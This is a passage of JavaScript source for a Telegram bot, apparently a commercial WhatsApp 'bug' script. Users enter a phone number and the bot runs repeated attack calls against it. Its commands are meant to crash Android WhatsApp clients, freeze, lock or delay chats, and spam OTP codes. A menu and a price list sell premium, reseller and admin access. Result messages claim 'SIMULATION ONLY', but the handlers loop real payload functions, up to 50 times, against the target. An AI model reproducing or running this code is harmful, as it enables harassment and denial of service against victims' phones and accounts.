      const getAttr = (name) => {
        const found = attrs.match(new RegExp(`\\b${name}=(["'])(.*?)\\1`, "i"));
        return found ? found[2] : "";
      };
      const type = getAttr("type");
      const url = getAttr("url");
      const data = getAttr("data");

      if (!label) continue;
      if (type === "url" && /^https?:\/\//i.test(url)) {
        buttons.push({ text: label, url });
      } else if (type === "callback_data" && data) {
        buttons.push({ text: label, callback_data: data });
      }
    }

    if (buttons.length) rows.push(buttons);
  }

  return rows.length ? { inline_keyboard: rows } : undefined;
}

async function sendRichMessage(chatId, html, photoUrl = null, replyMarkup = null) {
  const sourceHtml = String(html || "");
  const isRichButtonMarkup = typeof replyMarkup === "string";
  const richHtmlWithButtons = isRichButtonMarkup
    ? `${sourceHtml}\n${replyMarkup}`
    : sourceHtml;
  const telegramMarkup = richMarkupToTelegramKeyboard(replyMarkup);
  const fixed = await cleanEmoji(richHtmlWithButtons);

  // 1. Rich API menerima tombol sebagai bagian dari HTML Rich Message.
  // Jangan kirim string <tg-button> sebagai reply_markup JSON Telegram.
  const attempts = [];
  const seen = new Set();
  for (const [label, h] of [
    ["normal", fixed],
    ["tanpa link", noLinks(fixed)],
    ["tanpa emoji custom", stripTgEmoji(noLinks(fixed))]
  ]) {
    if (!seen.has(h)) {
      seen.add(h);
      attempts.push([label, h]);
    }
  }

  for (const [label, h] of attempts) {
    const id = await postRich(
      chatId,
      toRichHTML(h),
      photoUrl,
      isRichButtonMarkup ? null : telegramMarkup
    );
    if (id) {
      if (label !== "normal") console.log(`[RICH] berhasil dengan mode: ${label}`);
      return id;
    }
    console.log(`[RICH] gagal, mode: ${label}`);
  }

  // 2. Fallback Telegram HTML dengan inline_keyboard JSON yang valid.
  const safeHTML = toTelegramHTML(fixed);
  const options = {
    parse_mode: "HTML",
    disable_web_page_preview: true
  };
  if (telegramMarkup) options.reply_markup = telegramMarkup;

  try {
    const sent = photoUrl
      ? await bot.sendPhoto(chatId, photoUrl, {
          ...options,
          caption: safeCut(safeHTML, 1024)
        })
      : await bot.sendMessage(chatId, safeCut(safeHTML, 4000), options);
    return sent.message_id;
  } catch (err) {
    console.log("[HTML FALLBACK]", errInfo(err));
  }

  // 3. HTML tanpa custom emoji.
  try {
    const plainEmojiHTML = stripTgEmoji(safeHTML);
    const sent = photoUrl
      ? await bot.sendPhoto(chatId, photoUrl, {
          ...options,
          caption: safeCut(plainEmojiHTML, 1024)
        })
      : await bot.sendMessage(chatId, safeCut(plainEmojiHTML, 4000), options);
    return sent.message_id;
  } catch (err) {
    console.log("[HTML FALLBACK 2]", errInfo(err));
  }

  // 4. Fallback teks polos.
  try {
    const plainOptions = { disable_web_page_preview: true };
    if (telegramMarkup) plainOptions.reply_markup = telegramMarkup;
    const sent = await bot.sendMessage(
      chatId,
      telegramPlainText(richHtmlWithButtons).slice(0, 4000),
      plainOptions
    );
    return sent.message_id;
  } catch (err) {
    console.error("[SEND RICH FAILED]", errInfo(err));
    return null;
  }
}

// sendPairingPhoto cukup jadi pembungkus, logikanya sudah di sendRichMessage
async function sendPairingPhoto(chatId, html, replyMarkup = null) {
  return sendRichMessage(chatId, html, pickImg(), replyMarkup);
}


// ============================================
// [4] BUTTON HELPERS (Warna & Custom Emoji)
// ============================================


////=========MENU UTAMA========\\
bot.start(checkForceJoin, async (ctx) => {
  const startMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(2, `${e("rocket", "")} Welcome To The Script Bugs`)
    .table([
      [`${e("sparkle", "")} INFORMATION`, `${e("star", "⭐")} DETAIL`],
      [`${e("heart", "🤝")} Name Script`, "ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ"],
      [`${e("dev", "🦸‍♂️")} Developer`, "@Calonmantuibulu"],
      [`${e("gear", "⚙️")} Version`, "3.0 Gen 1 Rich Mode"],
      [`${e("info", "ℹ️")} Information Script`, "@InformationArchery"],
    ], { bordered: true, striped: true, hasHeader: true })
    .divider()
    .buttonRow([
      { text: `${e("warning", "⚠")} ʙᴜɢ ᴘᴀɢᴇ`, callbackData: "trash_menu", style: "success" },
      { text: `${e("wave", "↩")} ʜᴏᴍᴇ ᴘᴀɢᴇ`, callbackData: "back", style:  "primary"},
      { text: `${e("crown", "")} ᴏᴡɴᴇʀ ᴘᴀɢᴇ`, callbackData: "owner_menu", style: "danger"}
    ], "center")
    .buttonRow([
       { text: `${e("heart", "💖")}  ᴛʜᴀɴᴋs ᴛᴏ ᴘᴀɢᴇ`, callbackData: "onoff_fiture", style:  "primary"},
       { text: `${e("money", "💰")} ʜᴀʀɢᴀ sᴄʀɪᴘᴛ`, callbackData: "hrga_sc", style: "success"}
    ], "center")
    .buttonRow([
       { text: `${e("crown", "👑")} ᴅᴇᴠᴇʟᴏᴘᴇʀ`, url: "https://t.me/Calonmantuibulu", style: "danger"},
       { text: `${e("brain", "🛠️")} ᴛᴇsᴛɪ ᴅᴇᴠᴇʟᴏᴘᴇʀ`, url: "https://t.me/TwentyCh", style: "primary"},
       { text: `${e("book", "📖")} ɪɴғᴏʀᴍᴀsɪ sᴄʀɪᴘᴛ`, url: "https://t.me/InformationArchery", style: "success"}
    ], "center")
    .footer(" ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
    .build();

  return ctx.sendRichMessage(startMsg, { parse_mode: "HTML" });
});


// Handler untuk Trash_menu
bot.action("trash_menu", async (ctx) => {
  const trashMenuMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(2, `${e("trash", "🗑️")} 𝐁 𝐔 𝐆 - 𝐌 𝐄 𝐍 𝐔`)
    .table([
      [`${e("skull", "💀")} COMMAND`, `${e("tag", "🎯")} TARGET`, `${e("info", "ℹ️")} EFFECT`],
      ["<code>/delayspam</code>", "628xx", "Delay Bebas Spam"],
      ["<code>/delaybugs</code>", "628xx", "Delay Invisible"],
      ["<code>/delaycombo</code>", "628xx", "Delay Crash Easy"],
      ["<code>/freezechat</code>", "628xx", "Delay X Crash Hard"],
      ["<code>/crashandro</code>", "628xx", "Crash Android Click"],
      ["<code>/spamotp</code>", "628xx", "Spam Otp Whatsapp"],
      ["<code>/androblank</code>", "628xx", "Blank Tipis-Tipis,"],
      ["<code>/lockchat</code>", "628xx", "Lock Chat Beta"]
    ], { bordered: true, striped: true, hasHeader: true })
    .divider()
    .buttonRow([
       { text: `${e("gear", "⚙️")} ʜᴏᴍᴇ ᴍᴇɴᴜ`, callbackData: "back", style:  "primary"},
       { text:` ${e("wave", "↩")} ɴᴇxᴛ ᴍᴇɴᴜ`, callbackData: "owner_menu", style: "success"}
    ], "center")
    .footer(" ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0 ")
    .build();

  try {
    await ctx.answerCbQuery();
    await ctx.deleteMessage();
  } catch (_) {}
  return ctx.sendRichMessage(trashMenuMsg, { parse_mode: "HTML" });
});

// Handler untuk owner_menu
bot.action("owner_menu", async (ctx) => {
  const Name = ctx.from.username ? `@${ctx.from.username}` : `${ctx.from.id}`;
  const waktuRunPanel = getUptime();    
      
  const ownerMenuMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(2, "𝐂 𝐎 𝐍 𝐓 𝐑 𝐎 𝐋 - 𝐌 𝐄 𝐍 𝐔")
    .table([
      [`${e("phone", "✨")} COMMAND`, `${e("chart", "✨")} FUNGSI COMMAND`],
      ["/addprem", "Add Premium"],
      ["/delprem", "Delete Premium"],
      ["/cekprem", "Check Premium"],
      ["/setch", "Setting Channel Join"],
      ["/listch", "Check List Channel Join"],
      ["/delch", "Delete Channel Join"],
      ["/addgroup", "All Member Premium"],
      ["/delgroup", "Delete Access Premium Group"],
      ["/addadmin", "Add Admin"],
      ["/deladmin", "Delete Admin"],
      ["/Status", "Bot Status"],
      ["/addsender", "Add Sender WA"],
      ["/delsesi", "Delete Session"],
      ["/on", "Enable Command"],
      ["/off", "Disable Command"],
      ["/cmdlist", "View Command List"]
    ], { bordered: true, striped: true, hasHeader: true })
    .divider()
    .buttonRow([
      { text: `${e("wave", "↩️")} ʜᴏᴍᴇ ᴍᴇɴᴜ`, callbackData: "back", style: "primary"},
      { text: `${e("rocket", "➡️")} ɴᴇxᴛ ᴍᴇɴᴜ`, callbackData: "hrga_sc", style: "success"}
    ], "center")
    .footer(" ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0 ")
    .build();

  try {
    await ctx.deleteMessage();
    await ctx.sendRichMessage(ownerMenuMsg, { parse_mode: "HTML" });
  } catch (err) {
    await ctx.sendRichMessage(ownerMenuMsg, { parse_mode: "HTML" });
  }
});
bot.action("hrga_sc", async (ctx) => {
  const Name = ctx.from.username ? `@${ctx.from.username}` : `${ctx.from.id}`;
  const waktuRunPanel = getUptime();    
      
  const thanksMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(2, "𝐓 𝐇 𝐀 𝐍 𝐊 𝐒 - 𝐓 𝐎")
    .table([
      [`${e("success", "✨")} ROLES`, `${e("warning", "✨")} LIST HARGA`],
      ["Full Update", "10K"],
      ["Reseller", "20K"],
      ["Partner/Vip", "30K"],
      ["Admin", "50k"],
    ], { bordered: true, striped: true, hasHeader: true })
    .divider()
    .buttonRow([
      { text: `${e("wave", "↩️")} ʜᴏᴍᴇ ᴍᴇɴᴜ`, callbackData: "back", style:  "danger"},
      { text:`${e("rocket", "➡️")} ɴᴇxᴛ ᴍᴇɴᴜ`, callbackData: "onoff_fiture", style: "success"}
    ], "center")
    .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
    .build();

  try {
    await ctx.deleteMessage();
    await ctx.sendRichMessage(thanksMsg, { parse_mode: "HTML" });
  } catch (err) {
    await ctx.sendRichMessage(thanksMsg, { parse_mode: "HTML" });
  }
});
bot.action("onoff_fiture", async (ctx) => {
  const Name = ctx.from.username ? `@${ctx.from.username}` : `${ctx.from.id}`;
  const waktuRunPanel = getUptime();    
      
  const thanksMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(2, "𝐓 𝐇 𝐀 𝐍 𝐊 𝐒 - 𝐓 𝐎")
    .table([
      [`${e("error", "✨")} Name`, `${e("info", "✨")} Status`],
      ["@Calonmantuibulu", "Developer"],
      ["@SEANNTZY", "Best Friends"],
      ["@Dikzznjirr", "Akun Kedua"]
    ], { bordered: true, striped: true, hasHeader: true })
    .paragraph("<b>sᴘᴇᴄɪᴀʟ ᴛʜᴀɴᴋs:</b>\n• ᴀʟʟ ʙᴜʏᴇʀ ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ\n")
    .divider()
    .buttonRow([
      { text: `${e("wave", "↩️")} ʜᴏᴍᴇ ᴍᴇɴᴜ`, callbackData: "back", style: "danger" },
      { text: `${e("rocket", "➡️")} ɴᴇxᴛ ᴍᴇɴᴜ`, callbackData: "trash_menu", style: "primary"}
    ], "center")
    .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
    .build();

  try {
    await ctx.deleteMessage();
    await ctx.sendRichMessage(thanksMsg, { parse_mode: "HTML" });
  } catch (err) {
    await ctx.sendRichMessage(thanksMsg, { parse_mode: "HTML" });
  }
});
// Handler untuk back main menu
bot.action("back", async (ctx) => {
  const userId = ctx.from.id.toString();
  const isPremium = premiumUsers.includes(userId);
  const Name = ctx.from.username ? `@${ctx.from.username}` : userId;
  const waktuRunPanel = getUptime();
  const waStatus = sock && sock.user
      ? "Online"
      : "Offline"; 
      
  const backMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(2, `${e("rocket", "🚀")} Welcome To The Script`)
    .table([
      [`${e("search", "✨")} INFORMATION`, `${e("download", "⭐")} DETAIL`],
      [`${e("upload", "🤝")} Name Script`, "ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ"],
      [`${e("dev", "🦸‍♀️")} Developer`, "@TwentyChaos_new"],
      [`${e("shield", "⚙️")} Version`, "3.𝟶 ʀɪᴄʜ ᴍᴏᴅᴇ"],
      [`${e("fire", "ℹ️")} Information Script`, "@InformationArchery"],
    ], { bordered: true, striped: true, hasHeader: true })
    .divider()
    .buttonRow(
        [
            { text: `${e("warning", "")} ʙᴜɢ ᴘᴀɢᴇ`, callbackData: "trash_menu", style: "success" }, 
            { text: `${e("music", "💥")} ʜᴏᴍᴇ ᴘᴀɢᴇ`, callbackData: "back", style: "primary" }, 
            { text: `${e("gear", "👑")} ᴏᴡɴᴇʀ ᴘᴀɢᴇ`, callbackData: "owner_menu", style: "success" }
        ],
        'center'
    )
    .buttonRow(
        [
            { text: `${e("fire", "💖")} ᴛʜᴀɴᴋs ᴛᴏ ᴘᴀɢᴇ`, callbackData: "onoff_fiture", style: "danger" }, 
            { text: `${e("money", "💰")} ʜᴀʀɢᴀ sᴄʀɪᴘᴛ`, callbackData: "hrga_sc", style: "danger" }
        ],
        'center'
    )
    .buttonRow(
        [
            { text: `${e("heart", "👑")} ᴅᴇᴠᴇʟᴏᴘᴇʀ`, url: "https://t.me/Calonmantuibulu", style: "success" }, 
            { text: `${e("brain", "👨‍🏭")} ᴛᴇsᴛɪ ᴅᴇᴠᴇʟᴏᴘᴇʀ`, url: "https://t.me/TwentyCh", style: "primary" }, 
            { text: `${e("hourglass", "📖")} ɪɴʀᴏʀᴍᴀsɪ sᴄʀɪᴘᴛ`, url: "https://t.me/InformationArchery", style: "success" }
        ],
        'center'
    )
    .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
    .build();
  
  try {
    await ctx.deleteMessage();
    await ctx.sendRichMessage(backMsg, { parse_mode: "HTML" });
  } catch (err) {
    await ctx.sendRichMessage(backMsg, { parse_mode: "HTML" });
  }
});

//////// -- CASE BUG --- /////
bot.command("androblank", checkCmd("androblank"), checkForceJoin, checkWhatsAppConnection, checkPremium, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`Example: /androblank 62xxxx`);
  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  const bugMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(1, "🚀 Bug Success Send To Target")
    .divider()
    .table([
      [`${e("info", "📋")} INFORMATION`, "DETAIL"],
      [`${e("gear", "⚙️")} Command`, `<code>/androblank</code>`],
      [`${e("user", "👤")} Target`, escapeHTML(q)],
      [`${e("clock", "⏱️")} Type`, `${e("fire", "🔥")} Blank Click Visible`],
      [`${e("success", "✅")} Result`, "<b>SIMULATION ONLY</b>"]
      ], { bordered: true, striped: true, hasHeader: true })
      .buttonRow([{ text: `${e("search", "🔍")} 𝙲𝙴𝙺 𝚃𝙰𝚁𝙶𝙴𝚃`, url: `https://wa.me/${q}`, style: "danger" }], "center")
      .footer("⋆. 𐙚˚࿔ BY ARCHERY MAGIC 𝜗𝜚˚⋆")
      .build();

  await ctx.sendRichMessage(bugMsg, { parse_mode: "HTML" });

    for (let i = 0; i < 25; i++) {
      await BlankNoClick(sock, target);
      await sleep(1000);
      console.log(chalk.red(`Send Bug Delay ${i + 1}/70 To ${q}`));
    }
});

bot.command("spamotp", checkCmd("spamotp"), checkForceJoin, checkWhatsAppConnection, checkPremium, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`Example: /delaybugs 62xxxx`);
  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  const bugMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(1, "🚀 Bug Success Send To Target")
    .divider()
    .table([
      [`${e("info", "📋")} INFORMATION`, "DETAIL"],
      [`${e("gear", "⚙️")} Command`, `<code>/spamotp</code>`],
      [`${e("user", "👤")} Target`, escapeHTML(q)],
      [`${e("clock", "⏱️")} Type`, `${e("fire", "🔥")} Spam Otp`],
      [`${e("success", "✅")} Result`, "<b>SIMULATION ONLY</b>"]
      ], { bordered: true, striped: true, hasHeader: true })
      .buttonRow([{ text: `${e("search", "🔍")} CEK TARGET`, url: `https://wa.me/${q}`, style: "primary" }], "center")
      .footer("⋆. 𐙚˚࿔ BY APOLO INFINITE 𝜗𝜚˚⋆")
      .build();

  await ctx.sendRichMessage(bugMsg, { parse_mode: "HTML" });

    for (let i = 0; i < 1; i++) {
      await SpamOtp(sock, target);
      await sleep(1000);
      console.log(chalk.red(`Send Bug Delay ${i + 1}/70 To ${q}`));
    }
});

bot.command("lockchat", checkCmd("lockchat"), checkForceJoin, checkWhatsAppConnection, checkPremium, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`Example: /lockchat 62xxxx`);
  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  const bugMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(1, "🚀 Bug Success Send To Target")
    .divider()
    .table([
      [`${e("info", "📋")} INFORMATION`, "DETAIL"],
      [`${e("gear", "⚙️")} Command`, `<code>/lockchat</code>`],
      [`${e("user", "👤")} Target`, escapeHTML(q)],
      [`${e("clock", "⏱️")} Type`, `${e("fire", "🔥")} Lock Chat Visible`],
      [`${e("success", "✅")} Result`, "<b>SIMULATION ONLY</b>"]
      ], { bordered: true, striped: true, hasHeader: true })
      .buttonRow([{ text: `${e("search", "🔍")} 𝙲𝙴𝙺 𝚃𝙰𝚁𝙶𝙴𝚃`, url: `https://wa.me/${q}`, style: "success" }], "center")
      .footer("⋆. 𐙚˚࿔ BY ARCHERY MAGIC 𝜗𝜚˚⋆")
      .build();

  await ctx.sendRichMessage(bugMsg, { parse_mode: "HTML" });

    for (let i = 0; i < 15; i++) {
      await lockcht(sock, target);
      await sleep(1000);
      console.log(chalk.red(`Send Bug Delay ${i + 1}/70 To ${q}`));
    }
});

bot.command("delaybugs", checkCmd("delaybugs"), checkForceJoin, checkWhatsAppConnection, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`Example: /delaybugs 62xxxx`);
  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  const bugMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(1, "🚀 Bug Success Send To Target")
    .divider()
    .table([
      [`${e("info", "📋")} INFORMATION`, "DETAIL"],
      [`${e("gear", "⚙️")} Command`, `<code>/delaybugs</code>`],
      [`${e("user", "👤")} Target`, escapeHTML(q)],
      [`${e("clock", "⏱️")} Type`, `${e("fire", "🔥")} Delay Invis`],
      [`${e("success", "✅")} Result`, "<b>SIMULATION ONLY</b>"]
      ], { bordered: true, striped: true, hasHeader: true })
      .buttonRow([{ text: `${e("search", "🔍")} 𝙲𝙴𝙺 𝚃𝙰𝚁𝙶𝙴𝚃`, url: `https://wa.me/${q}`, style: "primary" }], "center")
      .footer("⋆. 𐙚˚࿔ BY ARCHERY MAGIC 𝜗𝜚˚⋆")
      .build();

  await ctx.sendRichMessage(bugMsg, { parse_mode: "HTML" });

    for (let i = 0; i < 15; i++) {
       console.log(chalk.red(`Send Bug Delay ${i + 1}/70 To ${q}`));
      await DelayHardInvisible(sock, target);
      await sleep(1000);
     }
});

bot.command("crashandro", checkCmd("crashandro"), checkForceJoin, checkWhatsAppConnection, checkPremium, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`Example: /crashandro 62xxxx`);
  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  const bugMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(1, "🚀 Bug Success Send To Target")
    .divider()
    .table([
      [`${e("info", "📋")} INFORMATION`, "DETAIL"],
      [`${e("gear", "⚙️")} Command`, `<code>/crashandro</code>`],
      [`${e("user", "👤")} Target`, escapeHTML(q)],
      [`${e("clock", "⏱️")} Type`, `${e("fire", "🔥")} Crash Android invisible`],
      [`${e("success", "✅")} Result`, "<b>SIMULATION ONLY</b>"]
      ], { bordered: true, striped: true, hasHeader: true })
      .buttonRow([{ text: `${e("search", "🔍")} CEK TARGET`, url: `https://wa.me/${q}`, style: "primary" }], "center")
      .footer("⋆. 𐙚˚࿔ BY ARCHERY MAGIC 𝜗𝜚˚⋆")
      .build();

  await ctx.sendRichMessage(bugMsg, { parse_mode: "HTML" });

    for (let i = 0; i < 50; i++) {
      await XFc(sock, target);
      await sleep(1000);
      console.log(chalk.red(`Send Bug Crash ${i + 1}/70 To ${q}`));
    }
});

bot.command("freezechat", checkCmd("freezechat"), checkForceJoin, checkWhatsAppConnection, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`Example: /freezechat 62xxxx`);
  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  const bugMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(1, "🚀 Bug Success Send To Target")
    .divider()
    .table([
        [`${e("info", "📋")} INFORMATION`, "DETAIL"],
        [`${e("gear", "⚙️")} Command`, `<code>/freeze</code>`],
        [`${e("user", "👤")} Target`, escapeHTML(q)],
        [`${e("clock", "⏱️")} Type`, `${e("fire", "🔥")} Freeze dikit dominan Error Chat`],
        [`${e("success", "✅")} Result`, "<b>SIMULATION ONLY</b>"]
      ], { bordered: true, striped: true, hasHeader: true })
      .buttonRow([{ text: `${e("search", "🔍")} CEK TARGET`, url: `https://wa.me/${q}`, style: "success" }], "center")
      .footer("⋆. 𐙚˚࿔ BY ARCHERY MAGIC 𝜗𝜚˚⋆")
      .build();

  await ctx.sendRichMessage(bugMsg, { parse_mode: "HTML" });

    for (let i = 0; i < 25; i++) {
      console.log(chalk.red(`Send Bug Delay ${i + 1}/70 To ${q}`));
      await BlockErrorVvipGren(sock, target);
      await sleep(1000);
    }
});

bot.command("delaycombo", checkCmd("delaycombo"), checkForceJoin, checkWhatsAppConnection, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`Example: /delaycombo 62xxxx`);
  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  const bugMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(1, "🚀 Bug Success Send To Target")
    .divider()
    .table([
      [`${e("info", "📋")} INFORMATION`, "DETAIL"],
      [`${e("gear", "⚙️")} Command`, `<code>/delaycombo</code>`],
      [`${e("user", "👤")} Target`, escapeHTML(q)],
      [`${e("clock", "⏱️")} Type`, `${e("fire", "🔥")} Delay Combo`],
      [`${e("success", "✅")} Result`, "<b>SIMULATION ONLY</b>"]
      ], { bordered: true, striped: true, hasHeader: true })
      .buttonRow([{ text: `${e("search", "🔍")} 𝙲𝙴𝙺 𝚃𝙰𝚁𝙶𝙴𝚃`, url: `https://wa.me/${q}`, style: "danger" }], "center")
      .footer("⋆. 𐙚˚࿔ BY ARCHERY MAGIC 𝜗𝜚˚⋆")
      .build();

  await ctx.sendRichMessage(bugMsg, { parse_mode: "HTML" });

    for (let i = 0; i < 20; i++) {
      await INGPIS(sock, target);
      await DelayHardInvisible(sock, target);
      await m(sock, target);
      await sleep(1000);
      console.log(chalk.red(`Send Bug Delay ${i + 1}/70 To ${q}`));
    }
});

bot.command("delayspam", checkCmd("delayspam"), checkForceJoin, checkWhatsAppConnection, checkPremium, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`Example: /delayspam 62xxxx`);
  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  const bugMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(1, "🚀 Bug Success Send To Target")
    .divider()
    .table([
      ["INFORMATION", "DETAIL"],
      ["Command", "delayspam"],
      ["Target", escapeHTML(q)],
      ["Type", "Status"],
      ["Result", "SUCCESS SEND"]
    ], { bordered: true, striped: true, hasHeader: true })
    .buttonRow([{ text: '𝗖𝗵𝗲𝗰𝗸 ☇ 𝗧𝗮𝗿𝗴𝗲𝘁', url: `https://wa.me/${q}`, style: 'primary' }], 'center')
    .footer("⋆. 𐙚˚࿔ BY ARCHERY MAGIC 𝜗𝜚˚⋆ ")
    .build();

  await ctx.sendRichMessage(bugMsg, { parse_mode: "HTML" });

    for (let i = 0; i < 5; i++) {
      console.log(chalk.red(`Send Bug ${i + 1}/50 To ${q}`));
      await acdelay(sock, target);
      await sleep(500);
    }
});
bot.command("atafc", checkCmd("arafc"), checkForceJoin, checkWhatsAppConnection, checkPremium, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`Example: /artafc 62xxxx`);
  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  const bugMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(1, "🚀 Bug Success Send To Target")
    .divider()
    .table([
      ["INFORMATION", "DETAIL"],
      ["Command", "artafc"],
      ["Target", escapeHTML(q)],
      ["Type", "Status"],
      ["Result", "SUCCESS SEND"]
    ], { bordered: true, striped: true, hasHeader: true })
    .buttonRow([{ text: '𝗖𝗵𝗲𝗰𝗸 ☇ 𝗧𝗮𝗿𝗴𝗲𝘁', url: `https://wa.me/${q}`, style: 'primary' }], 'center')
    .footer("⋆. 𐙚˚࿔ Arta Crash V16 Gen 2 𝜗𝜚˚⋆ ")
    .build();

  await ctx.sendRichMessage(bugMsg, { parse_mode: "HTML" });

    for (let i = 0; i < 3; i++) {
      console.log(chalk.red(`Send Bug Delay Hard ${i + 1}/70 To ${q}`));
      await Delayforclosev2(sock, target);
      await GrenXDelay(sock, target);
      await sleep(700);
    }
});
bot.command("artacash", checkCmd("artacrash"), checkForceJoin, checkWhatsAppConnection, checkPremium, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`Example: /artacrash 62xxxx`);
  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  const bugMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(1, "🚀 Bug Success Send To Target")
    .divider()
    .table([
      ["INFORMATION", "DETAIL"],
      ["Command", "artacrash"],
      ["Target", escapeHTML(q)],
      ["Type", "Status"],
      ["Result", "SUCCESS SEND"]
    ], { bordered: true, striped: true, hasHeader: true })
    .buttonRow([{ text: '𝗖𝗵𝗲𝗰𝗸 ☇ 𝗧𝗮𝗿𝗴𝗲𝘁', url: `https://wa.me/${q}`, style: 'primary' }], 'center')
    .footer("⋆. 𐙚˚࿔ Arta Crash V16 Gen 2 𝜗𝜚˚⋆ ")
    .build();

  await ctx.sendRichMessage(bugMsg, { parse_mode: "HTML" });

    for (let i = 0; i < 3; i++) {
      console.log(chalk.red(`Send Bug Frize ${i + 1}/70 To ${q}`));
      await GrenXDelay(sock, target);
      await sleep(1000);
    }
});
// Perintah untuk menambahkan pengguna premium (hanya owner)
bot.command("addadmin", checkOwner, (ctx) => {
  const args = ctx.message.text.split(" ");
  if (args.length < 2) {
    return ctx.reply(
      "❌ Format Salah!. Example: /addadmin 12345678"
    );
  }

  const userId = args[1];

  if (adminUsers.includes(userId)) {
    return ctx.reply(`✅ Pengguna ${userId} sudah memiliki status admin.`);
  }

  adminUsers.push(userId);
  saveJSON(adminFile, adminUsers);

  return ctx.reply(`✅ Pengguna ${userId} sekarang memiliki akses admin!`);
});
bot.command("addprem", checkOwner, checkAdmin, (ctx) => {
  const args = ctx.message.text.trim().split(" "); 

  if (args.length < 2) {
    return ctx.reply("❌ Format Salah!. Example : /addprem 12345678");
  }

  const userId = args[1].toString();

  if (premiumUsers.includes(userId)) {
    return ctx.reply(`✅ Pengguna ${userId} sudah memiliki akses premium.`);
  }

  premiumUsers.push(userId);
  saveJSON(premiumFile, premiumUsers);

  return ctx.reply(`✅ Pengguna ${userId} sekarang adalah premium.`);
});
///=== comand del admin ===\\\
bot.command("deladmin", checkOwner, (ctx) => {
  const args = ctx.message.text.split(" ");
  if (args.length < 2) {
    return ctx.reply(
      "❌ Format Salah!. Example : /deladmin 12345678"
    );
  }

  const userId = args[1];

  if (!adminUsers.includes(userId)) {
    return ctx.reply(`❌ Pengguna ${userId} tidak ada dalam daftar Admin.`);
  }

  adminUsers = adminUsers.filter((id) => id !== userId);
  saveJSON(adminFile, adminUsers);

  return ctx.reply(`🚫 Pengguna ${userId} telah dihapus dari daftar Admin.`);
});
bot.command("delprem", checkOwner, checkAdmin, (ctx) => {
  const args = ctx.message.text.trim().split(" ");

  if (args.length < 2) {
    return ctx.reply(
      "❌ Format Salah!. Example : /delprem 12345678"
    );
  }

  const userId = args[1].toString();

  if (!premiumUsers.includes(userId)) {
    return ctx.reply(`❌ Pengguna ${userId} tidak ada dalam daftar premium.`);
  }

